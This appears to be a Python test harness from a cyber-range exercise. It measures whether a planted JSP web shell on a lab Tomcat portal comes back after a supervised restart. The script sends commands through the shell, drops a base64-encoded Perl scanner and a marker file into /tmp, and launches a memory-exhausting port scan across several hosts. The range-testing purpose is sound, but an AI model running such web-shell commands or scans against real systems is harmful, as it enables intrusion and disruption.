"""Entry 164, the reviewer's must-fix: does the attacker's FOOTHOLD come back after a supervised Tomcat restart?
On a free foothold-start stand-up (strict, setting B), from the attacker's segment through the router, exactly as the
attacker reaches it: (1) run a command through the planted web shell; (2) drop files through it as the attacker did
(the scanner at /tmp/s.pl, a marker); (3) start run 1's scanner THROUGH THE SHELL with run 1's exact arguments, which
exhausts the portal's memory; (4) poll the shell every 2 s, recording when it stops answering and when it returns;
(5) after the scan, run commands again and check the dropped files are intact. Writes foothold_returns.json beside this
script. Usage (range up with start=foothold): .venv/bin/python <this> <scanner.pl>"""
import base64
import hashlib
import json
import os
import subprocess
import sys
import threading
import time
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
SHELL = "http://10.80.169.22:8080/includes/status.jsp?cmd="          # the run's entry machine and planted shell
FROM = "range-attacker"                                               # on the attacker's segment (10.80.81.0/24)


def shell(cmd, timeout=10):
    url = SHELL + urllib.parse.quote(cmd)
    r = subprocess.run(["sg", "docker", "-c", f"docker exec {FROM} wget -qO- -T {timeout} '{url}'"],
                       capture_output=True, text=True, timeout=timeout + 30)
    return r.returncode, r.stdout


def supervisor_lines():
    r = subprocess.run(["sg", "docker", "-c", "docker logs range-portal 2>&1 | grep -E 'duelswarm-supervisor:|supervise:'"],
                       capture_output=True, text=True)
    return [ln for ln in r.stdout.splitlines() if ln.strip()]


out = {"started": time.time()}
scanner = open(sys.argv[1], "rb").read()
scanner_sha = hashlib.sha256(scanner).hexdigest()
rc, o = shell("id; hostname")
out["before"] = {"rc": rc, "output": o.strip()}
b64 = base64.b64encode(scanner).decode()
rc, o = shell(f"echo '{b64}' | base64 -d > /tmp/s.pl; echo foothold-marker-$(date +%s) > /tmp/.marker; "
              f"sha256sum /tmp/s.pl; cat /tmp/.marker", timeout=20)
out["dropped"] = {"rc": rc, "output": o.strip()}
marker = o.strip().splitlines()[-1] if o.strip() else None


def scan():
    # run 1's command at 3.61 minutes, through the shell, as the attacker ran it
    out["scan"] = shell("perl /tmp/s.pl 10.80.102.185,10.80.115.18,10.80.181.46,10.80.190.13,10.80.200.28,"
                        "10.80.202.39 1-10000 1 500 2>&1 | sort -u 2>&1 | tail -3", timeout=240)


t = threading.Thread(target=scan)
t.start()
polls, t0 = [], time.time()
# poll until the shell has answered for 60 s straight after an outage and the scan has ended, or 20 minutes (the
# first try's 5-minute window ended while the attacker's own scanner still held the memory, before the shell returned)
while time.time() - t0 < 1200:
    rc, o = shell("echo alive", timeout=3)
    polls.append({"s": round(time.time() - t0, 1), "ok": rc == 0 and "alive" in o})
    bad = [p for p in polls if not p["ok"]]
    if bad and not t.is_alive() and polls[-1]["s"] - bad[-1]["s"] >= 60 and all(
            p["ok"] for p in polls if p["s"] > bad[-1]["s"]):
        break
    time.sleep(2)
t.join(timeout=60)
out["note"] = ("the web shell's output arrives inside the Struts showcase page (the application decorates every "
               "response, sitemesh on /*), before and after a restart alike; checks look for the output in it")
down = [p for p in polls if not p["ok"]]
out["polls"] = {"n": len(polls), "failed": len(down),
                "first_failure_s": down[0]["s"] if down else None,
                "last_failure_s": down[-1]["s"] if down else None,
                "ok_after_last_failure": bool(down) and any(p["ok"] and p["s"] > down[-1]["s"] for p in polls),
                "first_ok_after_outage_s": next((p["s"] for p in polls if down and p["ok"] and p["s"] > down[-1]["s"]),
                                                None),
                "longest_outage_s": None}
if down:                                                 # longest unbroken run of failed polls
    best, start, prev = 0.0, None, None
    for p in polls:
        if not p["ok"]:
            start = p["s"] if start is None else start
            prev = p["s"]
        elif start is not None:
            best, start = max(best, p["s"] - start), None
    out["polls"]["longest_outage_s"] = round(best, 1)
out["supervisor_lines"] = supervisor_lines()
rc, o = shell("id; cat /tmp/.marker; sha256sum /tmp/s.pl; ls -la /usr/local/tomcat/webapps/ROOT/includes/status.jsp",
              timeout=20)
out["after"] = {"rc": rc, "output": o.strip()}
out["checks"] = {
    "shell_ran_before": out["before"]["rc"] == 0 and "uid=" in out["before"]["output"],
    "tomcat_was_killed_and_restarted": len(out["supervisor_lines"]) >= 1,
    "shell_runs_commands_again": rc == 0 and "uid=" in o,
    "marker_intact": bool(marker) and marker in o,
    "scanner_intact": scanner_sha in o,
}
out["checks"]["foothold_returns"] = all(out["checks"].values())
json.dump(out, open(os.path.join(HERE, "foothold_returns.json"), "w"), indent=1)
print(json.dumps(out["checks"], indent=1))
print(json.dumps(out["polls"]))
